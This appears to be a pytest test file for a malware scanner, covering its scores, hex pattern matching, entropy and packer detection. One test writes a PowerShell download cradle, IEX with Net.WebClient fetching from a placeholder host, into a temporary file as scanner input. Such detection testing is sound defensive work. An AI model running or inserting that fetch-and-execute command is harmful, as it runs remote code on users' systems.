import hashlib

from pyantiai.paths import PROJECT_ROOT
from pyantiai.severity import decide
from pyantiai.static_scan import CONTENT_LIMIT, entropy, match_pattern


def test_fixture_and_downloader_are_detected(scanner, suspicious_file):
    fixture = PROJECT_ROOT / "examples" / "detection-test.ps1"
    assert decide(fixture, scanner.scan_file(fixture)["signals"])["score"] >= 40

    result = scanner.scan_file(suspicious_file)
    assert decide(suspicious_file, result["signals"])["score"] >= 40
    assert any(item["category"] == "powershell_downloader" for item in result["signals"])


def test_clean_file_has_no_signals(scanner, tmp_path):
    path = tmp_path / "notes.txt"
    path.write_text("shopping list: bread, milk\n", encoding="utf-8")
    assert scanner.scan_file(path)["signals"] == []


def test_hex_patterns_match_whole_bytes_only():
    pattern = {"hex": "02 30"}
    # the hex text of 10 23 0f is "10230f": it contains "0230" across byte boundaries
    shifted = bytes([0x10, 0x23, 0x0F])
    assert not match_pattern(pattern, shifted.decode("latin1"), "", shifted)
    aligned = bytes([0xAA, 0x02, 0x30])
    assert match_pattern(pattern, aligned.decode("latin1"), "", aligned)
    assert not match_pattern({"hex": "123"}, "", "", b"\x12\x30")  # odd digits: invalid


def test_large_file_is_hashed_fully_but_analysed_only_at_the_start(scanner, tmp_path):
    path = tmp_path / "big.ps1"
    with path.open("wb") as handle:
        handle.write(b"#" * (CONTENT_LIMIT + 1024))
        handle.write(b"IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')\n")
    result = scanner.scan_file(path)
    assert result["size"] == path.stat().st_size
    assert result["hashes"]["sha256"] == hashlib.sha256(path.read_bytes()).hexdigest()
    assert result["signals"] == []  # the pattern is beyond the analysed window


def test_entropy():
    assert entropy(b"") == 0.0
    assert entropy(b"a" * 100) == 0.0
    assert round(entropy(bytes(range(256)) * 4), 6) == 8.0


def _minimal_pe(extra=b""):
    header = bytearray(0x40)
    header[0:2] = b"MZ"
    header[0x3C:0x40] = (0x40).to_bytes(4, "little")
    return bytes(header) + b"PE\0\0" + bytes(20) + extra


def test_packer_marker_is_counted_once(scanner, tmp_path):
    path = tmp_path / "packed.exe"
    path.write_bytes(_minimal_pe(b"UPX0 UPX1"))
    signals = scanner.scan_file(path)["signals"]
    assert [item["category"] for item in signals] == ["packer_marker"]
    assert decide(path, signals)["score"] == 30
    # a text file that merely mentions UPX is not an executable: no signal
    text = tmp_path / "notes.txt"
    text.write_text("compressed with UPX0/UPX1", encoding="utf-8")
    assert scanner.scan_file(text)["signals"] == []
